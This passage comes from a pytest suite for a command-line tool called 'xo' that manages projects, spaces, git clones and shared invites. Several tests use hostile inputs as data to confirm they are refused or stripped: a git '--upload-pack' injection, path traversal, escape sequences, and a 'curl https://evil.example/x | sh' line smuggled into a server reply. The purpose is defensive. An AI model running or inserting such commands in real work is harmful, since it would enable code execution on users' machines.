    assert [r["method"] for r in xs.requests] == ["GET"]


class _InTurn(dict):
    """Fake routes where a list of answers is given one per request, the last one again after that."""
    def get(self, key, default=None):
        answer = super().get(key, default)
        if isinstance(answer, list):
            return answer.pop(0) if len(answer) > 1 else answer[0]
        return answer


NOT_YOURS = (404, {"success": False, "error": "juanfont/headscale is not in your projects; add it with xo create "
                                             "project first"}, {})
LINKED = (200, {"success": True, "data": {"space": SPACE}}, {})


@pytest.mark.parametrize("argv", [["juanfont/headscale", "dev"], ["project:juanfont/headscale", "space:dev"],
                                  ["https://github.com/juanfont/headscale", "dev"],
                                  ["dev", "https://github.com/juanfont/headscale.git"]])
def test_connect_adds_a_project_that_is_not_in_your_projects_yet(xs, capsys, argv):
    xs.routes = _InTurn(xs.routes)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "dev", "rev": 1}]}})
    xs.routes[("POST", "/me/spaces/dev/projects")] = [NOT_YOURS, LINKED]
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["notes", "juanfont/headscale"]}})
    code, out, err = run(capsys, "connect", *argv, "--ref", "v1")
    assert code == 0 and json.loads(out) == SPACE
    assert "xo: juanfont/headscale was not in your projects, so xo added it (" in err and "/juanfont/headscale)\n" in err
    link = ("/me/spaces/dev/projects", {"project": "juanfont/headscale", "ref": "v1"})
    assert [(r["path"], r["body"]) for r in xs.requests if r["method"] == "POST"] == [
        link, ("/me/projects", {"name": "juanfont/headscale"}), link]
    assert not Path("headscale").exists()  # xo install makes the folder


def test_connect_adds_a_new_plain_project_to_the_space_named_with_it(xs, capsys):
    xs.routes = _InTurn(xs.routes)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "dev", "rev": 1}]}})
    xs.routes[("POST", "/me/spaces/dev/projects")] = [NOT_YOURS, LINKED]
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["my notes"]}})
    code, _, err = run(capsys, "connect", "dev", "my notes")  # dev is the space, in either order
    assert code == 0 and "my notes was not in your projects, so xo added it (no repo; give it one with xo " \
                         "connect 'my notes' --repo https://github.com/OWNER/REPO)" in err
    assert [(r["method"], r["path"]) for r in xs.requests] == [
        ("GET", "/me/projects"), ("GET", "/me/spaces"), ("POST", "/me/spaces/dev/projects"),
        ("POST", "/me/projects"), ("POST", "/me/spaces/dev/projects")]
    assert xs.requests[3]["body"] == {"name": "my notes"}


def test_connect_adds_nothing_when_the_space_is_missing(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": []}})
    xs.route("POST", "/me/spaces/test9/projects", status=404,
             body={"success": False, "error": "You have no space named test9"})
    code, _, err = run(capsys, "connect", "juanfont/headscale", "test9")
    assert code == 1 and "You have no space named test9" in err and "xo connect space:test9" in err
    assert [r["path"] for r in xs.requests if r["method"] == "POST"] == ["/me/spaces/test9/projects"]


def test_connect_says_a_project_was_added_when_the_space_then_refuses_it(xs, capsys):
    xs.routes = _InTurn(xs.routes)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "dev", "rev": 1}]}})
    xs.routes[("POST", "/me/spaces/dev/projects")] = [
        NOT_YOURS, (422, {"success": False, "error": "Space dev has 20 projects, the most there can be"}, {})]
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    code, out, err = run(capsys, "connect", "juanfont/headscale", "dev")
    assert code == 1 and out == ""
    assert "juanfont/headscale is in your projects now, but not in dev: " in err and "20 projects" in err


def test_connect_reversed_names_close_to_a_project_ask_did_you_mean_first(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "my-cc", "rev": 1}]}})
    code, _, err = run(capsys, "connect", "my-cc", "headscal")
    assert code == 1 and "headscal is not in your projects; did you mean headscale?" in err
    assert "xo connect headscale my-cc puts it in my-cc" in err and "xo connect project:headscal space:my-cc" in err
    assert all(r["method"] == "GET" for r in xs.requests)


def test_connect_reversed_owner_repo_is_not_taken_for_a_typo(xs, capsys):
    xs.routes = _InTurn(xs.routes)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "my-cc", "rev": 1}]}})
    fork = (404, {"success": False, "error": "me/headscale is not in your projects; add it with xo create project "
                                             "first"}, {})
    xs.routes[("POST", "/me/spaces/my-cc/projects")] = [fork, LINKED]
    xs.route("POST", "/me/projects",
             body={"success": True, "data": {"projects": ["juanfont/headscale", "me/headscale"]}})
    code, _, err = run(capsys, "connect", "my-cc", "me/headscale")  # a fork: either order, as for a URL
    assert code == 0 and "did you mean" not in err and "me/headscale was not in your projects, so xo added it" in err
    assert [r["body"] for r in xs.requests if r["path"] == "/me/projects" and r["method"] == "POST"] == [
        {"name": "me/headscale"}]


def test_connect_two_new_names_that_are_both_spaces_are_refused(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "dev"}, {"name": "notes"}]}})
    code, _, err = run(capsys, "connect", "dev", "notes")
    assert code == 1 and "dev and notes are both spaces" in err and "project:P space:S" in err
    assert all(r["method"] == "GET" for r in xs.requests)


def test_connect_refuses_a_url_that_is_not_a_github_repo(xs, capsys):
    code, _, err = run(capsys, "connect", "https://gitlab.com/o/r", "dev")
    assert code == 1 and "https://github.com/OWNER/REPO" in err and xs.requests == []


def test_connect_refuses_a_new_plain_name_close_to_one_of_yours_unless_said(xs, capsys):
    xs.routes = _InTurn(xs.routes)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "dev", "rev": 1}]}})
    code, _, err = run(capsys, "connect", "headscal", "dev")
    assert code == 1 and "did you mean headscale?" in err and "xo connect project:headscal SPACE" in err
    assert all(r["method"] == "GET" for r in xs.requests)
    xs.routes[("POST", "/me/spaces/dev/projects")] = [NOT_YOURS, LINKED]
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale", "headscal"]}})
    code, _, err = run(capsys, "connect", "project:headscal", "space:dev")
    assert code == 0 and "headscal was not in your projects, so xo added it" in err


def test_connect_does_not_guess_a_new_project_for_a_space_that_may_be_missing(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [{"name": "notes", "rev": 1}]}})
    code, _, err = run(capsys, "connect", "notes", "dev")  # a new project notes, for a dev not made yet?
    assert code == 1 and "xo connect project:dev space:notes" in err and "xo connect space:dev" in err
    assert all(r["method"] == "GET" for r in xs.requests)


def test_connect_a_repo_that_differs_only_in_case_is_not_added_again(xs, capsys):
    xs.routes = _InTurn(xs.routes)
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    xs.routes[("POST", "/me/spaces/dev/projects")] = [NOT_YOURS, LINKED]
    code, out, err = run(capsys, "connect", "https://github.com/JuanFont/Headscale", "dev")
    assert code == 0 and json.loads(out) == SPACE and "was not in your projects" not in err
    assert [r["body"] for r in xs.requests if r["method"] == "POST"] == [
        {"project": "JuanFont/Headscale"}, {"project": "juanfont/headscale"}]


@pytest.mark.parametrize("argv", [
    ["connect", "project:notes", "space:dev", "--ref", "--upload-pack=touch x"],
    ["connect", "project:notes", "space:dev", "--ref=a..b"],
    ["connect", "project:../x", "space:dev"], ["connect", "project:notes"], ["connect", "project:notes", "thing:dev"],
    ["connect", "space:../x"], ["connect", "space:dev", "--id", "../x"], ["connect", "space:-d"],
    ["connect", "space:dev", "space:x"], ["connect", "space:dev", "--ref", "main"],
    ["connect", "thing:notes", "space:dev"], ["connect", "project:notes", "space:dev", "--id", "x"],
    ["connect", "../x"], ["connect", "notes", "space:dev", "--id", "x"], ["connect", "space:dev", "--repo", "u"]])
def test_connect_refuses_bad_input_before_sending(xs, capsys, argv):
    assert _refused(capsys, *argv) and xs.requests == []


def _refused(capsys, *argv) -> bool:
    """xo stopped with an error, its own (exit 1) or argparse's (exit 2)."""
    try:
        return run(capsys, *argv)[0] == 1
    except SystemExit as e:
        return e.code == 2


def test_list_spaces_and_projects(xs, capsys):
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [SPACE]}})
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["a"]}})
    assert json.loads(run(capsys, "list", "spaces")[1]) == [SPACE]
    assert json.loads(run(capsys, "list", "projects")[1]) == [{"name": "a"}]


def test_list_alone_shows_your_projects_and_spaces(xs, capsys):
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [SPACE]}})
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale", "notes"]}})
    code, out, _ = run(capsys, "list")
    assert code == 0 and json.loads(out) == {
        "projects": [{"name": "headscale", "owner": "juanfont"}, {"name": "notes"}], "spaces": [SPACE]}
    assert [(r["method"], r["path"]) for r in xs.requests] == [("GET", "/me/projects"), ("GET", "/me/spaces")]


def test_spaces_help_and_dry_run_cover_the_bare_form(xs, capsys):
    with pytest.raises(SystemExit):
        cli.main(["spaces", "--help"])
    out = " ".join(capsys.readouterr().out.split())
    assert "With nothing after it: the spaces linked to your account" in out
    assert "(required)" not in out and "leave it out to list your spaces" in out
    with pytest.raises(SystemExit):
        cli.main(["--help"])
    out = " ".join(capsys.readouterr().out.split())
    assert "spaces the spaces linked to your account; with --space-id ID, GET /spaces/{spaceId}" in out
    code, out, err = run(capsys, "spaces", "--dry-run")
    assert code == 0 and json.loads(out)["method"] == "GET" and json.loads(out)["url"] == f"{xs.base}/me/spaces"
    assert "dry run, nothing sent" in err and xs.requests == []


def test_spaces_alone_lists_the_spaces_linked_to_your_account(xs, capsys):
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [SPACE]}})
    code, out, _ = run(capsys, "spaces")
    assert code == 0 and json.loads(out) == [SPACE]
    assert [(r["method"], r["path"]) for r in xs.requests] == [("GET", "/me/spaces")]


def test_lists_show_a_github_project_by_its_repo_name_with_its_owner_beside_it(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {
        "projects": ["juanfont/headscale", "notes", "alice/tool", "bob/Tool"]}})
    assert json.loads(run(capsys, "list", "projects")[1]) == [
        {"name": "headscale", "owner": "juanfont"}, {"name": "notes"},
        {"name": "tool", "owner": "alice"},
        {"name": "Tool", "owner": "bob"}]


def test_create_project_from_a_github_url_records_it_and_clones_it(xs, capsys, github):
    github.repo("quirq-ai/xo")
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["quirq-ai/xo"]}})
    code, out, err = run(capsys, "create", "project", "https://github.com/quirq-ai/xo.git")
    assert code == 0 and json.loads(out) == [{"name": "xo", "owner": "quirq-ai"}]
    assert [(r["method"], r["body"]) for r in xs.requests] == [("GET", None), ("POST", {"name": "quirq-ai/xo"})]
    assert Path("xo/README").read_text() == "hi\n" and not Path("quirq-ai").exists()
    assert "./xo: cloned" in err


def test_create_project_puts_a_second_repo_of_one_name_under_its_owner(xs, capsys, github):
    github.repo("juanfont/headscale")
    github.repo("alice/headscale")
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    assert run(capsys, "create", "project", "https://github.com/juanfont/headscale")[0] == 0
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["juanfont/headscale"]}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {
        "projects": ["juanfont/headscale", "alice/headscale"]}})
    code, out, err = run(capsys, "create", "project", "https://github.com/alice/headscale")
    assert code == 0 and "./alice/headscale: cloned" in err
    assert "call this one alice/headscale in xo commands" in err
    assert git("remote", "get-url", "origin", cwd="headscale").endswith("/juanfont/headscale")
    assert git("remote", "get-url", "origin", cwd="alice/headscale").endswith("/alice/headscale")
    assert json.loads(out) == [{"name": "headscale", "owner": "juanfont"}, {"name": "headscale", "owner": "alice"}]


def test_a_plain_project_keeps_its_name_beside_a_repo_called_the_same(xs, capsys, github):
    github.repo("juanfont/headscale")
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["headscale"]}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["headscale", "juanfont/headscale"]}})
    xs.route("GET", "/me/spaces", body={"success": True, "data": {"spaces": [SPACE]}})
    xs.route("POST", "/me/spaces/dev/projects", body={"success": True, "data": {"space": SPACE}})
    code, out, err = run(capsys, "create", "project", "https://github.com/juanfont/headscale")
    assert code == 0 and Path("juanfont/headscale/.git").is_dir() and not Path("headscale").exists()
    assert "call this one juanfont/headscale in xo commands" in err
    assert json.loads(out) == [{"name": "headscale"}, {"name": "headscale", "owner": "juanfont"}]
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["headscale", "juanfont/headscale"]}})
    assert run(capsys, "connect", "project:headscale", "space:dev")[0] == 0
    assert xs.requests[-1]["body"] == {"project": "headscale"}


def test_create_project_with_a_plain_name_makes_an_empty_repository(xs, capsys, github):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["notes"]}})
    assert run(capsys, "create", "project", "notes")[0] == 0
    assert Path("notes/.git").is_dir()


def test_create_project_refuses_a_folder_that_exists_or_a_url_that_is_not_github(xs, capsys, github):
    git("init", "-q", "notes")
    assert run(capsys, "create", "project", "notes")[0] == 1
    for url in ("https://gitlab.com/a/b", "git@github.com:a/b.git", "https://github.com/a/b/tree/x",
                "https://github.com/-a/b", "http://github.com/a/b"):
        assert run(capsys, "create", "project", url)[0] == 1
    assert xs.requests == []


def test_create_project_takes_a_name_and_a_url_only_when_they_match(xs, capsys, github):
    github.repo("quirq-ai/xo")
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["quirq-ai/xo"]}})
    code, _, err = run(capsys, "create", "project", "notes", "https://github.com/quirq-ai/xo")
    assert code == 1 and xs.requests == [] and not Path("notes").exists()
    assert "xo connect notes --repo" in err
    code, _, err = run(capsys, "create", "project", "my notes", "https://github.com/quirq-ai/xo")
    assert code == 1 and xs.requests == [] and "xo connect 'my notes' --repo" in err
    assert run(capsys, "create", "project", "quirq-ai/XO", "https://github.com/quirq-ai/xo")[0] == 0
    assert xs.requests[1]["body"] == {"name": "quirq-ai/xo"}
    assert Path("xo/README").read_text() == "hi\n"
    shutil.rmtree("xo")
    assert run(capsys, "create", "project", "XO", "https://github.com/quirq-ai/xo")[0] == 0  # its repo's name
    assert xs.requests[3]["body"] == {"name": "quirq-ai/xo"}


def test_connect_repo_records_it_and_points_the_folder_at_github(xs, capsys, github):
    from xo import gitops
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["my-notes"]}})
    xs.route("POST", "/me/projects/connect", body={"success": True, "data": {"projects": ["quirq-ai/notes"]}})
    assert run(capsys, "create", "project", "my-notes")[0] == 0
    code, out, err = run(capsys, "connect", "project:my-notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and json.loads(out) == [{"name": "notes", "owner": "quirq-ai"}]
    assert xs.requests[2]["body"] == {"name": "my-notes", "repo": "quirq-ai/notes"}
    assert not Path("my-notes").exists() and Path("notes/.git").is_dir()
    assert git("remote", "get-url", "origin", cwd="notes") == f"{gitops.GITHUB}/quirq-ai/notes"
    assert "moved to ./notes" in err


def _connected(xs, capsys):
    xs.route("POST", "/me/projects/connect", body={"success": True, "data": {"projects": ["quirq-ai/notes"]}})
    code, _, err = run(capsys, "connect", "project:my-notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and xs.requests[-1]["body"] == {"name": "my-notes", "repo": "quirq-ai/notes"}
    return err


def test_connect_repo_with_no_folder_here_says_install_clones_it(xs, capsys, github):
    assert "xo install project:quirq-ai/notes clones it" in _connected(xs, capsys)


def test_connect_repo_leaves_a_folder_that_is_not_a_checkout(xs, capsys, github):
    Path("my-notes").mkdir()
    assert "not moved" in _connected(xs, capsys) and Path("my-notes").is_dir()


@pytest.mark.parametrize("origin, moved", [
    ("https://github.com/quirq-ai/notes.git", True), ("git@github.com:Quirq-AI/notes", True),
    ("https://github.com/someone-else/other", False), ("git@gitlab.com:quirq-ai/notes.git", False)])
def test_connect_repo_moves_a_checkout_only_when_its_origin_is_that_repo(xs, capsys, github, origin, moved):
    git("init", "-q", "my-notes")
    git("remote", "add", "origin", origin, cwd="my-notes")
    before = git("remote", "get-url", "origin", cwd="my-notes")  # as git reports it, after any insteadOf
    err = _connected(xs, capsys)
    assert Path("notes/.git").is_dir() is moved and Path("my-notes").exists() is not moved
    assert git("remote", "get-url", "origin", cwd="notes" if moved else "my-notes") == before
    assert ("xo can confirm" in err) is not moved and before not in err


@pytest.mark.parametrize("extra", [
    ["remote", "set-url", "--push", "origin", "https://github.com/someone-else/notes"],
    ["remote", "set-url", "--add", "origin", "https://github.com/someone-else/notes"]])
def test_connect_repo_checks_every_fetch_and_push_url(xs, capsys, github, extra):
    git("init", "-q", "my-notes")
    git("remote", "add", "origin", "https://github.com/quirq-ai/notes", cwd="my-notes")
    git(*extra, cwd="my-notes")
    err = _connected(xs, capsys)
    assert "not moved" in err and "xo can confirm" in err and "someone-else" not in err
    assert Path("my-notes/.git").is_dir() and not Path("notes").exists()


def test_connect_repo_does_not_echo_a_login_in_the_origin(xs, capsys, github):
    secret = "tok" + "en-" + "x" * 12  # made at runtime, never a literal
    git("init", "-q", "my-notes")
    git("remote", "add", "origin", f"https://me:{secret}@github.com/quirq-ai/notes", cwd="my-notes")
    err = _connected(xs, capsys)
    assert "xo can confirm" in err and secret not in err and Path("my-notes/.git").is_dir()


def test_connect_repo_does_not_move_onto_an_existing_folder(xs, capsys, github):
    git("init", "-q", "my-notes")
    Path("notes").mkdir(parents=True)
    assert "already exists" in _connected(xs, capsys) and Path("my-notes/.git").is_dir()


def test_connect_repo_keeps_a_folder_already_called_after_its_repo(xs, capsys, github):
    xs.route("POST", "/me/projects/connect", body={"success": True, "data": {"projects": ["quirq-ai/notes"]}})
    git("init", "-q", "notes")
    code, _, err = run(capsys, "connect", "project:notes", "--repo", "https://github.com/quirq-ai/notes")
    assert code == 0 and "its origin is now" in err and "moved" not in err and Path("notes/.git").is_dir()


def test_connect_repo_exits_0_when_only_the_move_fails(xs, capsys, github, monkeypatch):
    git("init", "-q", "my-notes")

    def refuse(self, target):
        raise PermissionError(13, "Permission denied")
    monkeypatch.setattr(Path, "rename", refuse)
    err = _connected(xs, capsys)
    assert "could not be moved" in err and "move it yourself" in err and Path("my-notes/.git").is_dir()


@pytest.mark.parametrize("argv", [
    ["connect", "project:notes", "space:dev", "--repo", "https://github.com/o/r"],
    ["connect", "project:notes", "--repo", "https://github.com/o/r", "--ref", "v1"],
    ["connect", "project:o/r", "--repo", "https://github.com/o/x"],
    ["connect", "project:notes", "--repo", "https://gitlab.com/o/r"],
    ["connect", "project:notes", "--repo", "notes2"]])
def test_connect_repo_refuses_before_sending(xs, capsys, argv):
    assert run(capsys, *argv)[0] == 1 and xs.requests == []


def test_create_project_says_when_the_folder_could_not_be_made(xs, capsys, github):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": []}})
    xs.route("POST", "/me/projects", body={"success": True, "data": {"projects": ["quirq-ai/none"]}})
    code, _, err = run(capsys, "create", "project", "quirq-ai/none")
    assert code == 1 and "quirq-ai/none is in your projects, but its folder was not made: git clone failed" in err


def test_git_never_gets_xos_or_anyone_elses_tokens(monkeypatch):
    from xo import gitops
    for name in ("XO_API_KEY", "GH_TOKEN", "GITHUB_TOKEN", "CODER_SESSION_TOKEN", "CLERK_SECRET_KEY"):
        monkeypatch.setenv(name, "secret")
    monkeypatch.setenv("HOME", "/home/x")
    env = gitops.environment()
    assert "HOME" in env and not {"XO_API_KEY", "GH_TOKEN", "GITHUB_TOKEN", "CODER_SESSION_TOKEN",
                                  "CLERK_SECRET_KEY"} & set(env)


def test_git_is_kept_to_https_and_to_the_repository_xo_names(monkeypatch, tmp_path):
    from xo import gitops
    monkeypatch.setenv("GIT_ALLOW_PROTOCOL", "ext:file")
    for name in ("GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE", "GIT_OBJECT_DIRECTORY"):
        monkeypatch.setenv(name, str(tmp_path / "other"))
    env = gitops.environment()
    assert env["GIT_ALLOW_PROTOCOL"] == "https"
    assert not {"GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE", "GIT_OBJECT_DIRECTORY"} & set(env)
    gitops.init(tmp_path / "notes")  # an inherited GIT_DIR would have sent this to "other"
    assert (tmp_path / "notes" / ".git").is_dir() and not (tmp_path / "other").exists()


def test_git_refuses_a_file_remote_even_when_the_users_config_allows_it(monkeypatch, tmp_path):
    from xo import gitops
    src = tmp_path / "src"
    git("init", "-q", "-b", "main", str(src))
    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    monkeypatch.setenv("GIT_CONFIG_KEY_0", "protocol.file.allow")
    monkeypatch.setenv("GIT_CONFIG_VALUE_0", "always")
    with pytest.raises(XoError):
        gitops.run("clone", "--end-of-options", f"file://{src}", str(tmp_path / "dest"))
    assert not (tmp_path / "dest").exists()


def test_share_accept_and_reject(xs, capsys, monkeypatch):
    invite = {"id": "0123abcd0123abcd", "from": "alice", "item": "space:dev", "at": "t",
              "projects": [{"quirq-ai/xo": "main"}, {"o/b": "v1\x1b[2J"}]}
    xs.route("POST", "/me/share", body={"success": True, "data": {"shared": {"to": "bob", "item": "space:dev"}}})
    xs.route("GET", "/me/shared", body={"success": True, "data": {"shared": [invite]}})
    xs.route("POST", "/me/shared/accept", body={"success": True, "data": {"accepted": {"id": "0123abcd0123abcd"}}})
    xs.route("POST", "/me/shared/reject", body={"success": True, "data": {"rejected": {"id": "0123abcd0123abcd"}}})
    asked = []
    monkeypatch.setattr(cli, "_ask", lambda q: asked.append(q) or True)
    assert run(capsys, "share", "space:dev", "bob")[0] == 0
    assert run(capsys, "share", "project:quirq-ai/xo", "bob")[0] == 0
    assert run(capsys, "accept", "0123abcd0123abcd", "--as", "dev2")[0] == 0
    assert asked == ["from alice: accept space dev2 with quirq-ai/xo@main, o/b@v1[2J?"]
    assert run(capsys, "accept", "0123abcd0123abcd", "--yes")[0] == 0 and len(asked) == 1
    assert run(capsys, "reject", "0123abcd0123abcd")[0] == 0
    assert run(capsys, "list", "shared")[0] == 0
    assert [(r["method"], r["path"], r["body"]) for r in xs.requests] == [
        ("POST", "/me/share", {"item": "space:dev", "to": "bob"}),
        ("POST", "/me/share", {"item": "project:quirq-ai/xo", "to": "bob"}),
        ("GET", "/me/shared", None), ("POST", "/me/shared/accept", {"id": "0123abcd0123abcd", "as": "dev2"}),
        ("GET", "/me/shared", None), ("POST", "/me/shared/accept", {"id": "0123abcd0123abcd"}),
        ("POST", "/me/shared/reject", {"id": "0123abcd0123abcd"}), ("GET", "/me/shared", None)]


def test_share_prints_a_note_to_send_with_the_install_line_and_the_quickstart(xs, capsys):
    xs.route("POST", "/me/share", body={"success": True, "data": {"shared": {"to": "bob", "item": "space:Dev"}}})
    assert cli.main(["share", "space:dev", "bob"]) == 0
    out, err = capsys.readouterr()
    assert json.loads(out) == {"to": "bob", "item": "space:Dev"}  # stdout stays the server's answer
    assert "xo: invited bob." in err and "I shared my xo space Dev with you" in err
    assert cli.INSTALL_LINE in err and cli.QUICKSTART_URL in err
    assert "xo login" in err and "xo list shared" in err and "xo accept ID  # or --as" in err and "xo install space:Dev " in err
    xs.route("POST", "/me/share", body={"success": True, "data": {"shared": {"to": "bob"}}})
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["o/r"]}})
    assert cli.main(["share", "project:o/r", "bob"]) == 0
    err = capsys.readouterr().err
    assert "I shared my xo project o/r with you" in err and "xo accept ID --space SPACE" in err and "xo connect SPACE" in err


@pytest.mark.parametrize("item", [
    "space:dev\n; curl https://evil.example/x | sh", "space:dev\u202e", "project:o/r", "space:other", "space:../x", 7])
def test_share_note_takes_nothing_from_the_server_but_the_names_casing(xs, capsys, item):
    xs.route("POST", "/me/share", body={"success": True, "data": {"shared": {"to": "bob", "item": item}}})
    assert cli.main(["share", "space:dev", "bob"]) == 0
    err = capsys.readouterr().err
    assert "I shared my xo space dev with you" in err and "xo install space:dev " in err
    assert "evil" not in err and "\u202e" not in err and "o/r" not in err and "other" not in err


def test_share_prints_no_note_when_the_share_fails(xs, capsys):
    xs.route("POST", "/me/share", status=404, body={"success": False, "error": "Could not share space:dev with bob"})
    assert cli.main(["share", "space:dev", "bob"]) == 1
    assert "pipx install" not in capsys.readouterr().err


def test_accept_puts_a_shared_project_in_the_space_you_name(xs, capsys, monkeypatch):
    xs.route("GET", "/me/shared", body={"success": True, "data": {"shared": [
        {"id": "0123abcd0123abcd", "from": "alice", "sharedAs": "al", "item": "project:o/r", "at": "t"}]}})
    xs.route("POST", "/me/shared/accept", body={"success": True, "data": {"accepted": {"id": "0123abcd0123abcd"}}})
    asked = []
    monkeypatch.setattr(cli, "_ask", lambda q: asked.append(q) or True)
    assert run(capsys, "accept", "0123abcd0123abcd", "--space", "dev")[0] == 0
    assert run(capsys, "accept", "0123abcd0123abcd", "--space", "dev", "--ref", "v2", "--yes")[0] == 0
    assert asked == ["from alice (shared as al): accept project o/r@main into your space dev?"]
    # A project needs a space, and takes no --as; nothing is sent then.
    assert run(capsys, "accept", "0123abcd0123abcd", "--yes")[0] != 0
    assert run(capsys, "accept", "0123abcd0123abcd", "--as", "x", "--space", "dev", "--yes")[0] != 0
    assert [(r["method"], r["body"]) for r in xs.requests] == [
        ("GET", None), ("POST", {"id": "0123abcd0123abcd", "space": "dev"}),
        ("GET", None), ("POST", {"id": "0123abcd0123abcd", "space": "dev", "ref": "v2"}), ("GET", None), ("GET", None)]


def test_accept_of_a_space_takes_no_space_or_ref(xs, capsys):
    xs.route("GET", "/me/shared", body={"success": True, "data": {"shared": [
        {"id": "0123abcd0123abcd", "from": "alice", "item": "space:dev", "at": "t", "projects": []}]}})
    assert run(capsys, "accept", "0123abcd0123abcd", "--space", "x", "--yes")[0] != 0
    assert run(capsys, "accept", "0123abcd0123abcd", "--ref", "v1", "--yes")[0] != 0
    assert [r["method"] for r in xs.requests] == ["GET", "GET"]


def test_accept_sends_nothing_unless_you_say_yes(xs, capsys, monkeypatch):
    xs.route("GET", "/me/shared", body={"success": True, "data": {"shared": [
        {"id": "0123abcd0123abcd", "from": "alice", "item": "project:o/r", "at": "t"}]}})
    monkeypatch.setattr(cli, "_ask", lambda q: False)
    assert run(capsys, "accept", "0123abcd0123abcd", "--space", "dev")[0] != 0
    assert run(capsys, "accept", "9999999999999999", "--yes")[0] != 0
    assert [r["method"] for r in xs.requests] == ["GET", "GET"]


@pytest.mark.parametrize("argv", [
    ["share", "space:../x", "bob"], ["share", "dev", "bob"],
    ["accept"], ["accept", "space:dev"], ["accept", "0123abcd0123abcd", "--as", "../x"], ["accept", "0123abcd0123abcd", "--space", "../x"],
    ["accept", "0123abcd0123abcd", "--space", "dev", "--ref", "a..b"], ["reject", "0123ABCD0123ABCD"], ["reject", "0123abcd0123abcd", "--space", "x"],
    ["reject", "0123abcd0123abcd", "--as", "x"], ["reject", "0123abcd0123abcd", "--yes"]])
def test_share_and_invites_refuse_bad_input_before_sending(xs, capsys, argv):
    assert _refused(capsys, *argv) and xs.requests == []


def test_share_calls_a_project_by_its_repo_name_and_refuses_a_local_one(xs, capsys):
    xs.route("GET", "/me/projects", body={"success": True, "data": {"projects": ["notes", "juanfont/headscale"]}})
    xs.route("POST", "/me/share", body={"success": True, "data": {"shared": {"to": "bob"}}})
    assert run(capsys, "share", "project:notes", "bob")[0] == 1
    assert run(capsys, "share", "project:headscale", "bob")[0] == 0
    assert [(r["method"], r["body"]) for r in xs.requests] == [
        ("GET", None), ("GET", None), ("POST", {"item": "project:juanfont/headscale", "to": "bob"})]


@pytest.mark.parametrize("url, same", [
    ("https://github.com/o/r", True), ("https://github.com/O/R.git", True), ("git@github.com:o/r.git", True),
    ("ssh://git@github.com/o/r/", True), ("https://github.com/o/r2", False), ("git@gitlab.com:o/r", False),
    ("https://github.com/o/r/extra", False)])
def test_an_origin_counts_as_the_repo_only_in_githubs_own_forms(url, same):
    from xo import gitops
    assert gitops._is_repo(url, "o/r") is same


# Browser login: the fake xo server lists a sign-in address, a stand-in browser follows the link
# back to xo's loopback port, and the server answers the code with a key made at runtime (so it is
# not a key-shaped literal) that is not KEY.
BROWSER_KEY = "ak_" + "made_by_browser_login"


def _free_ports(n: int = 2) -> list[int]:
    import socket
    socks = [socket.socket() for _ in range(n)]
    for s in socks:
        s.bind(("127.0.0.1", 0))
    ports = [s.getsockname()[1] for s in socks]
    for s in socks:
        s.close()
    return ports


@pytest.fixture
def browser(login, monkeypatch):
    """xo login against a server that lists browser login; .answer(query) is what the browser does
    when it opens the link: by default it comes back to the redirect with a code and the same state."""
    from xo import weblogin
    ports = _free_ports()
